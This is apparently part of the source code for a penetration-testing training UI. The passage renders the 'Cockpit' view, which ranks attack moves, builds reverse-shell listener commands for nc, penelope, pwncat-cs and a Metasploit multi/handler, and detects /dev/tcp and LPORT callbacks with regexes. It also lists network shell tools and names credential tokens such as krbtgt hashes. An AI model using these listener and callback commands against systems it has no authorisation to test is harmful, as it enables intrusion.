/*!
 * obol ui - routes/path.js - THE COCKPIT (formerly "Coach" / "Next Steps").
 * NOTE FOR DEVELOPERS & AGENTS: In the user-facing UI and documentation, this workspace is
 * called "Cockpit" (and its top card is the "Cockpit HUD"). In the codebase, its route hash is
 * `#/path`, its JS namespace is `OBOL.coach` / `OBOL.routes.path`, and its CSS selectors use
 * `.coach-*` and `.ns-*`. Keep these internal identifiers intact to preserve test and link stability.
 *
 * A proof-gated operator cockpit: ranked next moves from the engine, each with its *why*, its
 * copy-ready command variant(s), its *does-not-prove* honesty line, and what it *produces*.
 * NO toggles/switches here - command *building* lives in the Tools route. Blocked moves are
 * listed with their unmet-prereq reason; adding the unlocking fact promotes them live.
 */
(function (root) {
  'use strict';
  var OBOL = root.OBOL = root.OBOL || {};
  var U = OBOL.util;
  if (typeof OBOL.ic !== 'function') OBOL.ic = function () { return ''; };

  function esc(s) { return U.esc(s); }

  // Scope lens (teaching filter, orthogonal to fact-gating): narrow the visible moves to a syllabus level
  // so a newcomer isn't handed the whole arsenal at once. Default 'oscp+' (displayed as OSCP) includes the
  // full modern OSCP/PEN-200 syllabus and hides only the handful of genuinely out-of-scope edge CVEs
  // (zerologon/noPac/PrintNightmare/MS14-068/SCCM/WSUS); the operator flips to All any time.
  var LENS_KEY = 'obol.scope-lens', LENS_ORDER = { oscp: 1, 'oscp+': 1, beyond: 2, all: 2 };
  function lensGet() {
    try {
      var v = localStorage.getItem(LENS_KEY) || localStorage.getItem('obol.scope.lens.v1');
      if (v === 'all') return 'all';
      if (v === 'oscp' || v === 'oscp+') return 'oscp+';
    } catch (e) {}
    try {
      var eng = (OBOL.store && OBOL.store.active) ? OBOL.store.active() : null;
      if (eng && eng.profile && OBOL.profile && OBOL.profile.defaultLens) {
        var dl = OBOL.profile.defaultLens(eng.profile);
        return dl === 'all' ? 'all' : 'oscp+';
      }
    } catch (e) {}
    return 'oscp+';
  }
  function lensSet(v) {
    var norm = v === 'all' ? 'all' : 'oscp+';
    try { localStorage.setItem(LENS_KEY, norm); localStorage.setItem('obol.scope.lens.v1', norm); } catch (e) {}
  }
  function scopeAllowed(scope, lens) { if (lens === 'all') return true; return LENS_ORDER[scope || 'oscp'] <= LENS_ORDER[lens]; }

  var CAMPAIGN_KEY = 'obol.campaign';
  function campaignGet() { try { var v = sessionStorage.getItem(CAMPAIGN_KEY) || 'all'; return v; } catch (e) { return 'all'; } }
  function campaignSet(v) { try { sessionStorage.setItem(CAMPAIGN_KEY, v); } catch (e) {} }

  // A slim one-line status strip linking to the global Loadout: not-set-up CTA, or a synced summary that
  // nudges a re-sync once the box snapshot is stale. Reads the per-browser profile straight from
  // localStorage (no dependency on the lazy arsenal.js), so it renders on the coach without loading it.
  var ARSENAL_STALE_DAYS = 21;
  function arsenalProfile() {
    try {
      var raw = (typeof localStorage !== 'undefined' && localStorage) ? localStorage.getItem('obol.arsenal-profile') : null;
      if (raw) return JSON.parse(raw);
    } catch (e) {}
    try {
      if (OBOL.arsenal && typeof OBOL.arsenal.profileGet === 'function') return OBOL.arsenal.profileGet();
    } catch (e2) {}
    return null;
  }
  var VETTED_LOADOUT_CLI_CLASSES = { pipx: 1, apt: 1, 'release-bin': 1, go: 1, kali: 1 };
  var SELF_CONTAINED_METHOD_TOOLS = {
    python: 1, python2: 1, python3: 1, java: 1, ruby: 1, perl: 1, php: 1, node: 1,
    bash: 1, sh: 1, zsh: 1, pwsh: 1, powershell: 1,
    curl: 1, wget: 1, nc: 1, ncat: 1, netcat: 1, socat: 1, openssl: 1,
    gcc: 1, 'g++': 1, cc: 1, make: 1, base64: 1, tar: 1, unzip: 1, gzip: 1, git: 1, ssh: 1, scp: 1
  };
  function vettedLoadoutCliForCmd(cmdObj, prof) {
    if (!cmdObj || !prof || !prof.tools) return null;
    var execLoc = (OBOL.pack && OBOL.pack.commandExecutionLocus)
      ? OBOL.pack.commandExecutionLocus(cmdObj)
      : (cmdObj.locus || 'remote');
    if (execLoc !== 'remote') return null;
    var A = OBOL.ARSENAL || {};
    var cands = [];
    if (cmdObj.tool) cands.push(String(cmdObj.tool));
    if (Array.isArray(cmdObj.tools)) {
      for (var ti = 0; ti < cmdObj.tools.length; ti++) {
        if (cmdObj.tools[ti]) cands.push(String(cmdObj.tools[ti]));
      }
    }
    if (!cands.length && cmdObj.run) {
      var firstTok = String(cmdObj.run).trim().split(/\s+/)[0] || '';
      firstTok = firstTok.replace(/^.*\//, '');
      if (firstTok && firstTok.indexOf('=') < 0) cands.push(firstTok);
    }
    var matched = null;
    for (var i = 0; i < cands.length; i++) {
      var rawName = String(cands[i] || '').trim().toLowerCase();
      if (!rawName) continue;
      var e = A[rawName];
      if (e && e.class === 'git') return null;
      if (SELF_CONTAINED_METHOD_TOOLS[rawName] || (e && SELF_CONTAINED_METHOD_TOOLS[e.key])) continue;
      if (!e || !VETTED_LOADOUT_CLI_CLASSES[e.class]) continue;
      var rec = prof.tools[e.key];
      if (rec && rec.present === true && !matched) matched = e;
    }
    if (cmdObj.run) {
      var runTokens = String(cmdObj.run).split(/[\s"'`;|&()<>]+/);
      for (var ri = 0; ri < runTokens.length; ri++) {
        var rt = runTokens[ri].replace(/^.*\//, '').toLowerCase();
        if (!rt) continue;
        var re = A[rt];
        if (re && re.class === 'git') return null;
      }
    }
    return matched;
  }
  // Commands ALWAYS render as authored - we never gate a move on what we think the box has. But once the box
  // is synced, if a command's tool isn't present, add a quiet "install it" nudge beneath it (never hiding it).
  // Only nudge for tools obol actually PROVISIONS (apt/pipx/git/release/material/staged) - never for base Kali
  // tools (class 'kali') or shell builtins. Those ship by default, so flagging nmap as "missing" would just
  // look broken, and there's no install command to offer anyway; the Loadout band handles any true Kali gap.
  function missingToolHint(action, v) {
    var prof = arsenalProfile(); if (!prof) return '';
    var A = (OBOL.ARSENAL) || {};
    var names = []; if (v && v.tool) names.push(v.tool);
    if (action && action.tools) names = names.concat(action.tools); if (action && action.tool) names.push(action.tool);
    var seen = {}, miss = [];
    names.forEach(function (t) {
      if (!t) return; var e = A[String(t).toLowerCase()];
      if (!e || e.class === 'builtin' || e.class === 'kali' || seen[e.key]) return; seen[e.key] = 1;
      var rec = (prof.tools || {})[e.key];
      var present = (rec && rec.present) || (prof.cloned && prof.cloned[e.key]) || (prof.digests && prof.digests[e.key])
        || ((prof.staged || []).indexOf(e.dest || '\0') >= 0);
      if (!present) miss.push(e);
    });
    if (!miss.length) return '';
    return '<div class="cmd-missing">' + OBOL.ic('bolt') + ' Not On Your Box: ' + miss.map(function (e) {
      var how = e.install ? '<code class="cmd-miss-cmd" data-copy="' + U.attr(e.install) + '" title="Click to copy">' + esc(e.install) + '</code>'
        : (e.manual_url ? '<a href="' + U.attr(e.manual_url) + '" target="_blank" rel="noopener">get it ↗</a>' : 'see Loadout');
      return '<b>' + esc(e.label || e.key) + '</b> ' + how;
    }).join(' · ') + ' · <a href="#/loadout">Loadout →</a></div>';
  }
  function arsenalStrip() {
    var p = arsenalProfile();
    if (!p) {
      return '<a class="lo-strip lo-strip-cta" href="#/loadout"><span class="lo-strip-ico">' + OBOL.ic('gear') + '</span>'
        + '<span class="lo-strip-txt">Set up your attack box, OBOL tailors every command to the tools you have</span>'
        + '<span class="lo-strip-go">Loadout →</span></a>';
    }
    var present = 0; try { Object.keys(p.tools || {}).forEach(function (k) { if (p.tools[k] && p.tools[k].present) present++; }); } catch (e) {}
    var ageDays = p.savedAt ? (Date.now() - p.savedAt) / 86400000 : 0;
    var stale = ageDays > ARSENAL_STALE_DAYS;
    var txt = stale
      ? ('Loadout synced ' + Math.round(ageDays) + 'd ago, re-sync your box?')
      : ('Loadout: ' + present + ' tools · ' + (p.staged || []).length + ' staged ready');
    return '<a class="lo-strip ' + (stale ? 'lo-strip-stale' : 'lo-strip-ok') + '" href="#/loadout">'
      + '<span class="lo-strip-ico">' + (stale ? OBOL.ic('bolt') : OBOL.ic('check')) + '</span>'
      + '<span class="lo-strip-txt">' + esc(txt) + '</span><span class="lo-strip-go">Loadout →</span></a>';
  }

  function arsenalHeroBadge() {
    var p = arsenalProfile();
    if (!p) {
      return '<a class="hero-loadout-badge lo-cta" href="#/loadout" title="Set up your attack box, OBOL tailors every command">'
        + '<span class="lo-badge-ico">' + (OBOL.ic ? OBOL.ic('gear') : '') + '</span>'
        + '<span class="lo-badge-txt">Setup Attack Box</span>'
        + '<span class="lo-badge-go">Loadout →</span></a>';
    }
    var present = 0; try { Object.keys(p.tools || {}).forEach(function (k) { if (p.tools[k] && p.tools[k].present) present++; }); } catch (e) {}
    var ageDays = p.savedAt ? (Date.now() - p.savedAt) / 86400000 : 0;
    var stale = ageDays > ARSENAL_STALE_DAYS;
    var txt = stale
      ? ('Loadout: Sync Stale (' + Math.round(ageDays) + 'd)')
      : ('Loadout: ' + present + ' Tools Ready');
    return '<a class="hero-loadout-badge ' + (stale ? 'lo-stale' : 'lo-ok') + '" href="#/loadout" title="' + esc(txt) + '">'
      + '<span class="lo-badge-ico">' + (stale ? OBOL.ic('bolt') : OBOL.ic('check')) + '</span>'
      + '<span class="lo-badge-txt">' + esc(txt) + '</span>'
      + '<span class="lo-badge-go">→</span></a>';
  }

  // When defense-enum has proven endpoint controls, warn the operator (remote-first) rather than nudging
  // them onto a monitored host. Detection only - obol surfaces the posture, it does not evade anything.
  function defenseAdvisory(facts) {
    if (!facts.has('defense.control')) return '';
    var postFoothold = !!(facts && typeof facts.has === 'function' && (
      facts.has('foothold.linux') || facts.has('foothold.windows') || facts.has('access.shell') ||
      facts.has('access.root') || facts.has('access.admin') || facts.has('access.system') ||
      facts.has('objective.root_flag')
    ));
    var vals = []; try { vals = facts.values('defense.control') || []; } catch (e) {}
    if (!vals.length) vals = [{}];
    var bits = [], rateBits = [];
    vals.forEach(function (v) {
      if (!v) return;
      if (v.clm && bits.indexOf('Constrained Language Mode') < 0) bits.push('Constrained Language Mode');
      if (v.applocker && bits.indexOf('AppLocker enforced') < 0) bits.push('AppLocker enforced');
      if (v.defender && bits.indexOf('Defender real-time on') < 0) bits.push('Defender real-time on');
      if (v.exclusion_count) bits.push(v.exclusion_count + ' Defender exclusion' + (v.exclusion_count === 1 ? '' : 's'));
      if (!postFoothold && (v.kind === 'rate_limit' || v.rate_limited || /fail2ban/i.test(String(v.control || v.product || '')))) {
        var rlLabel = (v.product || v.control || 'rate-limit') + (v.version ? (' ' + v.version) : '');
        if (rateBits.indexOf(rlLabel) < 0) rateBits.push(rlLabel);
      }
    });
    if (!bits.length && !rateBits.length) return '';
    if (rateBits.length && !bits.length) {
      return '<div class="coach-defense"><span class="coach-defense-ico">' + OBOL.ic('shield') + '</span>'
        + '<span>Rate-limit / IP-ban protection detected (<strong>' + esc(rateBits.join(', ')) + '</strong>). Test credentials gently (1-2 probes at a time) to avoid temporary IP bans or timeouts.</span></div>';
    }
    var allBits = bits.concat(rateBits.map(function (r) { return r + ' rate-limit'; }));
    var what = allBits.length ? allBits.join(' \u00b7 ') : 'endpoint controls active';
    return '<div class="coach-defense"><span class="coach-defense-ico">' + OBOL.ic('shield') + '</span>'
      + '<span>Endpoint defenses detected, <strong>' + esc(what) + '</strong>. Prefer remote-first moves; on-host tooling may be seen.</span></div>';
  }

  // Tokens that come from proven facts, the engagement params, or the workspace - the operator fills
  // these on the sidebar or by pasting evidence, so they stay a "needs:" hint, not a text box.
  var DERIVED_TOKENS = {
    target: 1, domain: 1, basedn: 1, dc: 1, user: 1, password: 1, nthash: 1, lhost: 1, lport: 1,
    ps_revshell_b64: 1, gtfobins_sudo: 1, gtfobins_suid: 1,
    userlist: 1, hashfile: 1, wordlist: 1, dc_netbios: 1, dc_account: 1, domain_sid: 1,
    target_sam: 1, group: 1, ca_name: 1, template: 1, pfx: 1, nmap_ports: 1, krbtgt_hash: 1,
  };
  // Ad-hoc, operator-supplied free-text tokens get an inline fill box right on the card (the coach
  // stays a builder-free surface - this only completes a placeholder, no toggles). Nice labels/hints:
  var FILL_LABEL = { command: 'run on host', cmd: 'command', lport: 'listener port', rport: 'remote port', payload: 'payload', outfile: 'output file', url: 'URL', share: 'share', file: 'file', listener: 'listener',
    // privesc / cloud module tokens (values you discover from the previous step)
    suid_bin: 'SUID binary path', hijack_name: 'hijacked name', dll_name: 'DLL name', dll_path: 'writable DLL dir', task_target: 'task target path', task_name: 'task name', service: 'service name',
    sid: 'Oracle SID', sudo_command: 'allowed sudo command', kernel: 'kernel version', access_key: 'AWS access key', secret_key: 'AWS secret key', token: 'AWS session token', instance: 'EC2 instance id',
    // phase-B module tokens (values you discover from the previous step)
    clsid: 'hijackable CLSID', writable_dir: 'writable directory', unit: 'systemd unit', unit_path: 'unit file path', resource_group: 'Azure resource group', vm_name: 'Azure VM name', bearer: 'bearer token', dc_fqdn: 'DC FQDN', ca_name: 'CA name', nthash: 'NT hash',
    // discover-from-previous-step values swept out of <angle-bracket> dead text
    gmsa_account: 'gMSA account', forest_root_sid: 'forest root SID', database: 'database name', index: 'index name', internal_cidr: 'internal CIDR', internal_host: 'internal host', export: 'NFS export path', module: 'rsync module', masterkey_file: 'masterkey file', user_sid: 'user SID', credential_blob: 'credential blob', masterkey_hex: 'unwrapped masterkey (hex)', blob: 'credential blob file',
    // phase-E module tokens
    spoofed_name: 'spoofed DNS name', victim_fqdn: 'victim FQDN', wordlist: 'wordlist path', rid: 'computer RID', iface: 'your interface', project: 'GCP project id', secret: 'secret name',
    // phase-F module tokens
    endpoint: 'API endpoint path', cookie: 'session cookie',
    // phase-G module tokens
    exploit_src: 'exploit source file', script_path: 'root script path', script_dir: 'script directory', staged_b64: 'Step 1 Base64' };
  var FILL_PH = { command: 'e.g. whoami /all', cmd: 'e.g. id', lport: '4444', payload: 'windows/x64/…', outfile: 'out.txt', url: 'http://…', share: 'C$', file: 'C:\\path\\file',
    suid_bin: '/usr/local/bin/backup', hijack_name: 'backup', dll_name: 'config', dll_path: 'C:\\Program Files\\App', task_target: 'C:\\Scripts\\backup.bat', task_name: '\\VulnBackup', service: 'VulnAppSvc',
    sid: 'ORCL', sudo_command: '/usr/sbin/apache2ctl', kernel: '5.8.0', access_key: 'ASIA…', secret_key: 'wJalr…', token: 'IQoJb…', instance: 'i-0abc123',
    clsid: '{0ABCD...}', writable_dir: '/opt/backups', unit: 'backup.service', unit_path: '/etc/systemd/system/backup.service', resource_group: 'rg-prod', vm_name: 'web-vm', bearer: 'eyJ0eXA…', dc_fqdn: 'dc01.acme.internal', ca_name: 'acme-DC01-CA', nthash: 'aad3b…',
    staged_b64: 'Paste Base64 from Step 1 (or paste Step 1 output into OBOL)' };

  // "Set up the file this move reads" - obol proved the user list / hashes, so it hands back a
  // copy-paste heredoc that writes the exact file {{userlist}}/{{hashfile}} now points at. This is
  // the browser stand-in for obol materializing loot/users.txt on disk: obol can't write the
  // operator's box, so it gives them the one command that does, with the names it already parsed.
  // A stable short id for a prep step, keyed by WHAT it writes AND the exact bytes it writes, so a dismissed
  // step stays gone while its content is unchanged but RE-APPEARS the moment the content changes (you proved
  // more users, so the file obol would write is different and worth re-running). djb2 over the command text.
  function prepHash(s) { var h = 5381; s = String(s || ''); for (var i = 0; i < s.length; i++) h = ((h << 5) + h + s.charCodeAt(i)) | 0; return (h >>> 0).toString(36); }
  function prepDoneMap() { var e = OBOL.store.active(); return (e && e.ui && e.ui.prepDone) || {}; }

  var LISTENER_TOOLS = [
    { id: 'penelope', label: 'Penelope', build: function (p, priv, isWin) { return (priv ? 'sudo ' : '') + 'penelope ' + (isWin ? '-U ' : '') + '-p ' + p + ' -ms 20'; } },
    { id: 'rlwrap-nc', label: 'rlwrap + nc', build: function (p, priv) { return (priv ? 'sudo ' : '') + 'rlwrap -cAr nc -lvnp ' + p; } },
    { id: 'nc', label: 'nc', build: function (p, priv) { return (priv ? 'sudo ' : '') + 'nc -lvnp ' + p; } },
    { id: 'pwncat', label: 'pwncat-cs', build: function (p, priv) { return (priv ? 'sudo ' : '') + 'pwncat-cs -lp ' + p; } }
  ];
  function activeListenerToolId(eng) {
    var saved = (eng && eng.ui && eng.ui.listenerTool) || '';
    if (!saved) {
      try { if (typeof localStorage !== 'undefined' && localStorage) saved = localStorage.getItem('obol.listener-tool') || ''; } catch (e) {}
    }
    for (var i = 0; i < LISTENER_TOOLS.length; i++) {
      if (LISTENER_TOOLS[i].id === saved) return saved;
    }
    return 'penelope';
  }
  function extractCallbackListenerPort(action, cmdObj, filledCmd, dirs, eng, tgtIp, facts) {
    if (!action || !cmdObj) return null;
    var prods = Array.isArray(action.produces) ? action.produces : [];
    var producesSession = prods.some(function (k) {
      return k === 'foothold.linux' || k === 'foothold.windows' || k === 'access.shell'
        || k === 'access.admin' || k === 'access.root' || k === 'access.system' || k === 'foothold.webshell';
    });
    if (!producesSession) return null;
    var rawRun = String(cmdObj.run || '');
    var fullRun = String(filledCmd || rawRun);
    if (!rawRun && !fullRun) return null;
    if (/\bredis-rogue-server\b/i.test(rawRun)) return null;
    if (/^\s*msfvenom\b/i.test(rawRun) && !/(?:&&|;|\|\|)\s*(?:\(\s*)?(?:sudo\s+(?:-[A-Za-z]+\s+)*)?(?:timeout\s+\S+\s+)?(?:\[\s+-[a-z]\s+\S+\s+\]\s*\|\|\s*)?(?:python[23]?|searchsploit|curl|wget|bash|sh|ruby|perl|nc|ncat|smbclient|ftp|php)\b/i.test(rawRun)) return null;
    if (/\b(?:msfconsole|multi\/handler|penelope|pwncat(?:-cs)?)\b|\b(?:nc|ncat|netcat)\s+-[A-Za-z0-9]*l|\bsocat\b[^\r\n]*\bLISTEN:/i.test(rawRun)) return null;
    var usesCallbackInRun = /(?:--lport|-lport|\bLPORT)(?:=|\s+)|\/dev\/tcp\/|\{\{(?:lhost|lport|ps_revshell_b64)(?:\|[^}]*)?\}\}/i.test(rawRun + '\n' + fullRun);
    if (!usesCallbackInRun && cmdObj.method && Number(cmdObj.method_step || 0) > 1 && Array.isArray(action.commands)) {
      usesCallbackInRun = action.commands.some(function (sc) {
        return sc && sc.method === cmdObj.method && /(?:\/dev\/tcp\/|\{\{(?:lhost|lport|ps_revshell_b64)(?:\|[^}]*)?\}\})/i.test(String(sc.run || ''));
      });
    }
    if (!usesCallbackInRun) return null;
    var portStr = '', hardcoded = false;
    var explicitLP = cmdObj.listener_port != null ? String(cmdObj.listener_port).trim() : '';
    var flagM = /(?:--lport|-lport|\bLPORT)(?:=|\s+)['"]?(\d{1,5})\b/i.exec(fullRun);
    var tcpM = !flagM && /\/dev\/tcp\/[^\s/]+\/(\d{1,5})\b/.exec(fullRun);
    var tokM = /\{\{(?:lport(?:\|(\d{1,5}))?|ps_revshell_b64)\}\}/i.exec(rawRun) || /\{\{lport(?:\|(\d{1,5}))?\}\}/i.exec(explicitLP);
    if (explicitLP && /^\d{1,5}$/.test(explicitLP)) {
      portStr = explicitLP;
      hardcoded = true;
    } else if (flagM) {
      portStr = flagM[1];
      hardcoded = !tokM;
    } else if (tcpM) {
      portStr = tcpM[1];
      hardcoded = !tokM;
    } else if (tokM) {
      var resolvedLp = '';
      if (OBOL.ports && typeof OBOL.ports.resolveLport === 'function') {
        var lpRes = OBOL.ports.resolveLport(eng, facts || (eng && eng.facts), { target: tgtIp || (dirs && dirs.target) || (eng && eng.activeTarget) || '' });
        if (lpRes && lpRes.port) resolvedLp = String(lpRes.port);
      }
      portStr = String(resolvedLp || (dirs && dirs.lport) || (eng && eng.params && eng.params.lport) || tokM[1] || '443');
    }
    var p = parseInt(portStr, 10);
    if (!p || p < 1 || p > 65535) return null;
    var combinedRun = rawRun + "\n" + fullRun;
    var isMsf = /(?:^|\s)-(?:M|-module)\s+met_inject\b|\bwindows\/(?:x64\/)?meterpreter\b|\blinux\/(?:x64|x86)\/meterpreter\b|\bmulti\/handler\b/i.test(combinedRun);
    var payM = /\b((?:windows|linux)\/(?:x64\/|x86\/)?meterpreter\/[a-z0-9_]+)\b/i.exec(combinedRun);
    return { port: p, hardcoded: hardcoded, framework: isMsf ? "msf" : "shell", meterpreterPayload: payM ? payM[1] : "" };
  }
  function listenerPrepStep(portInfo, activeEng, key, done, tgtIp, isWinTarget) {
    var p = portInfo.port;
    var priv = p < 1024;
    var isMsf = portInfo.framework === 'msf';
    var sidebarLp = String((activeEng && activeEng.params && activeEng.params.lport) || "4444");
    var overridesSidebar = !!(portInfo.hardcoded && sidebarLp && sidebarLp !== String(p));
    var chosenId = activeListenerToolId(activeEng);
    var chosen = LISTENER_TOOLS[0];
    for (var i = 0; i < LISTENER_TOOLS.length; i++) {
      if (LISTENER_TOOLS[i].id === chosenId) { chosen = LISTENER_TOOLS[i]; break; }
    }
    var msfPayload = portInfo.meterpreterPayload || (isWinTarget ? 'windows/x64/meterpreter/reverse_tcp' : 'linux/x64/meterpreter/reverse_tcp');
    var cmd = isMsf
      ? ((priv ? 'sudo ' : '') + 'msfconsole -q -x "use exploit/multi/handler; set payload ' + msfPayload + '; set LHOST 0.0.0.0; set LPORT ' + p + '; run"')
      : chosen.build(p, priv, isWinTarget);
    var chosenLbl = isMsf ? 'msfconsole multi/handler' : chosen.label;
    if (done) {
      return '<div class="cmd cmd-prep is-prep-done">'
        + '<div class="cmd-head"><span class="cmd-tag">Done</span>'
        + '<span class="cmd-variant">Listener on port ' + p + ' (' + esc(chosenLbl) + ') ready</span>'
        + '<button class="btn-ghost prep-undo" data-prep="' + esc(key) + '" title="Show listener setup again">Show</button></div></div>';
    }
    var pills = '';
    if (isMsf) {
      pills = '<span class="prep-listener-pills"><span class="prep-listener-btn is-active">msfconsole multi/handler</span></span>';
    } else {
      pills = '<span class="prep-listener-pills" role="group" aria-label="Choose listener tool">';
      for (var j = 0; j < LISTENER_TOOLS.length; j++) {
        var lt = LISTENER_TOOLS[j];
        var isOn = lt.id === chosen.id;
        pills += '<button type="button" class="prep-listener-btn' + (isOn ? ' is-active' : '') + '" data-listener-tool="' + esc(lt.id) + '" aria-pressed="' + (isOn ? 'true' : 'false') + '">' + esc(lt.label) + '</button>';
      }
      pills += '</span>';
    }
    var portBarHtml = "";
    if (!portInfo.hardcoded && OBOL.ports && typeof OBOL.ports.resolveLport === "function") {
      var tFacts = (tgtIp && OBOL.store && OBOL.store.factSetForTarget) ? OBOL.store.factSetForTarget(tgtIp) : (activeEng && activeEng.facts);
      var lpMeta = OBOL.ports.resolveLport(activeEng, tFacts, { target: tgtIp });
      var rotHtml = "";
      if (lpMeta && lpMeta.rotatedFrom) {
        var rotCbPort = typeof lpMeta.rotatedFrom === "object" ? lpMeta.rotatedFrom.port : lpMeta.rotatedFrom;
        var bo = lpMeta.busyOwner;
        var boPenSat = bo && bo.tool === "Penelope" && Number(bo.sessionCount || 0) >= (Number(bo.maxSessions) > 0 ? Number(bo.maxSessions) : 5);
        var rotCbReason = boPenSat
          ? ("Penelope " + Number(bo.sessionCount || 0) + "/" + (Number(bo.maxSessions) || 5) + " cap")
          : ((typeof lpMeta.rotatedFrom === "object" ? lpMeta.rotatedFrom.reason : "") || "busy");
        rotHtml = '<span class="prep-port-rotated">Auto-rotated :' + esc(rotCbPort) + ' -> :' + esc(String(p)) + ' (' + esc(rotCbReason) + ')</span>';
      }
      var candList = (lpMeta && Array.isArray(lpMeta.candidates) && lpMeta.candidates.length) ? lpMeta.candidates : [{ port: "443" }, { port: "8443" }, { port: "8080" }, { port: "53" }];
      var swHtml = '<span class="prep-port-pills" role="group" aria-label="Switch callback port">';
      for (var ci = 0; ci < candList.length; ci++) {
        var cp = candList[ci];
        if (!cp || cp.egressBlocked) continue;
        var isCurPort = String(cp.port) === String(p);
        var isBusyPort = !!cp.busy && !isCurPort;
        var isLingeringPort = !!cp.lingering && !isBusyPort;
        var isNearCapPen = !!cp.penelopeNearCap && !isLingeringPort;
        var showCbTag = (isBusyPort || isLingeringPort || isNearCapPen || (isCurPort && cp.busy)) && cp.pillTag;
        var isReusablePenPill = Boolean(cp.reusablePenelope && !isLingeringPort);
        var isDisabledCb = isBusyPort && !isReusablePenPill;
        var pCls = "prep-port-pill" + (isCurPort ? " is-active" : "") + (isBusyPort ? " is-busy" : "") + (isLingeringPort ? " is-lingering" : "") + (isReusablePenPill ? " is-reusable-penelope" : "") + (isNearCapPen ? " is-pen-near-cap" : "");
        var pTitle = cp.tooltip
          ? cp.tooltip
          : (isBusyPort ? (":" + cp.port + " busy (" + (cp.busyLabel || "active") + ")") : ("Use callback port :" + cp.port));
        var pLbl = ":" + cp.port + (showCbTag ? (" (" + cp.pillTag + ")") : "");
        var lingCbStyle = (isNearCapPen || (isLingeringPort && !isCurPort) || (cp.penelopeSaturated && !isLingeringPort))
          ? ' style="border-color:rgba(210,153,34,0.65);color:#e3b341"'
          : (isReusablePenPill && !isCurPort ? ' style="border-color:rgba(88,166,255,0.45);color:#79c0ff;cursor:pointer"' : '');
        swHtml += '<button type="button" class="' + pCls + '" data-select-card-port="callback:' + esc(cp.port) + '" data-target-ip="' + esc(tgtIp || '') + '"' + (isDisabledCb ? ' disabled' : '') + lingCbStyle + ' title="' + U.attr(pTitle) + '">' + esc(pLbl) + '</button>';
      }
      swHtml += '</span>';
      var curCbOwner = (typeof OBOL.ports.describePortOwner === "function")
        ? OBOL.ports.describePortOwner(activeEng, tFacts, String(p), { currentTarget: tgtIp, forRole: "callback", selectedAsCallback: true })
        : null;
      var cbOwnerNoteHtml = "";
      if (curCbOwner && curCbOwner.callout) {
        var noteStyle = (curCbOwner.reusablePenelope && !curCbOwner.penelopeNearCap && !curCbOwner.penelopeSaturated)
          ? 'margin-top:4px;padding:5px 8px;border-radius:4px;font-size:11px;line-height:1.35;background:rgba(56,139,253,0.12);border:1px solid rgba(88,166,255,0.38);color:#79c0ff'
          : 'margin-top:4px;padding:5px 8px;border-radius:4px;font-size:11px;line-height:1.35;background:rgba(210,153,34,0.12);border:1px solid rgba(210,153,34,0.38);color:#e3b341';
        cbOwnerNoteHtml = '<div class="prep-port-owner-note" style="' + noteStyle + '">' + esc(curCbOwner.callout) + '</div>';
      }
      portBarHtml = '<div class="prep-port-bar"><span class="prep-port-lbl">Callback Port:</span>' + swHtml + rotHtml + '<button type="button" class="btn-ghost prep-port-drawer-link" data-open-portfw-drawer="1">Ports Drawer</button></div>' + cbOwnerNoteHtml;
    }
    var reusingPenelope = Boolean(!isMsf && chosen.id === 'penelope' && typeof curCbOwner !== 'undefined' && curCbOwner && curCbOwner.reusablePenelope);
    var nearCapPen = Boolean(reusingPenelope && curCbOwner && curCbOwner.penelopeNearCap);
    var noteParts = [];
    if (isMsf) {
      noteParts.push("Start Metasploit multi/handler in a separate Kali tab first (Penelope/nc cannot catch staged Meterpreter; LHOST 0.0.0.0 handles direct and Ligolo-forwarded callbacks)." + (priv ? " Uses sudo for :" + p + "." : ""));
    } else if (nearCapPen) {
      noteParts.push("Penelope on :" + p + " already holds " + curCbOwner.sessionCount + "/" + curCbOwner.maxSessions + " sessions (default --max-sessions 5 cap). Click a spare port pill above (e.g. :8443 or :4444) for a fresh listener, or restart Penelope with -ms 20.");
      if (priv) noteParts.push("If a later non-sudo penelope run hits a ~/.penelope PermissionError, run: sudo chown -R \"$(id -un):$(id -gn)\" ~/.penelope.");
    } else if (reusingPenelope) {
      noteParts.push("Penelope already listens on :" + p + " (supports multiple concurrent sessions; keep your existing Penelope tab open and new shells join as Session [2]+).");
      if (priv) noteParts.push("If a later non-sudo penelope run hits a ~/.penelope PermissionError, run: sudo chown -R \"$(id -un):$(id -gn)\" ~/.penelope.");
    } else {
      noteParts.push("Start in a separate Kali tab first" + (priv ? " (sudo needed for :" + p + ")" : "") + (overridesSidebar ? " (overrides LPORT " + sidebarLp + " for egress reliability)" : "") + ".");
      if (chosen.id === "penelope") {
        noteParts.push((isWinTarget ? "Uses -U to skip Readline on Windows; " : "Auto-upgrades PTY (add -U on Windows); ") + "-ms 20 raises the default 5-session/host limit (omit -ms 20 on older pre-v0.21 builds).");
        if (priv) noteParts.push("If a later non-sudo penelope run hits a ~/.penelope PermissionError, run: sudo chown -R \"$(id -un):$(id -gn)\" ~/.penelope.");
      }
      noteParts.push("After connecting, run whoami/id and paste output here.");
    }
    var variantLbl = nearCapPen
      ? ('Penelope on port ' + p + ' near ' + curCbOwner.sessionCount + '/' + curCbOwner.maxSessions + ' cap - spare port recommended')
      : (reusingPenelope
        ? ('reuses active Penelope on port ' + p + ' (multi-session)')
        : ('opens port ' + p + ' on Kali' + (overridesSidebar ? ' (egress-safe override)' : '')));
    return '<div class="cmd cmd-prep cmd-prep-listener">'
      + '<div class="cmd-head"><span class="cmd-tag">Start Listener</span>'
      + '<span class="prep-locus-badge prep-locus-kali">RUN ON KALI</span>'
      + '<span class="cmd-variant">' + esc(variantLbl) + '</span>'
      + pills
      + '<button class="btn-copy" data-copy="' + U.attr(cmd) + '" title="Copy listener command">Copy</button>'
      + '<button class="btn-ghost prep-done" data-prep="' + esc(key) + '" title="Hide once your listener is running">Got It</button></div>'
      + portBarHtml
      + '<pre class="cmd-run"><code>' + esc(cmd) + '</code></pre>'
      + '<div class="cmd-note">' + esc(noteParts.join(" ")) + '</div></div>';
  }

  // One "Set Up First" step. obol can't see the operator's disk, so a prep step can't auto-detect "done";
  // instead it carries a "Got It" control that collapses it to a single line (persisted per engagement), and
  // a "Show" to bring it back. This keeps the big heredoc from eating the card once the file has been written.
  function hasActiveLigoloListener(activeEng, port) {
    if (!activeEng || !Array.isArray(activeEng.facts) || !port) return false;
    var pStr = String(port);
    var latestActiveIdx = -1, latestDropIdx = -1;
    var latestActiveTs = 0, latestDropTs = 0;
    for (var i = 0; i < activeEng.facts.length; i++) {
      var f = activeEng.facts[i];
      if (!f || f.state !== 'supported') continue;
      var ts = Number(f.created_at || 0);
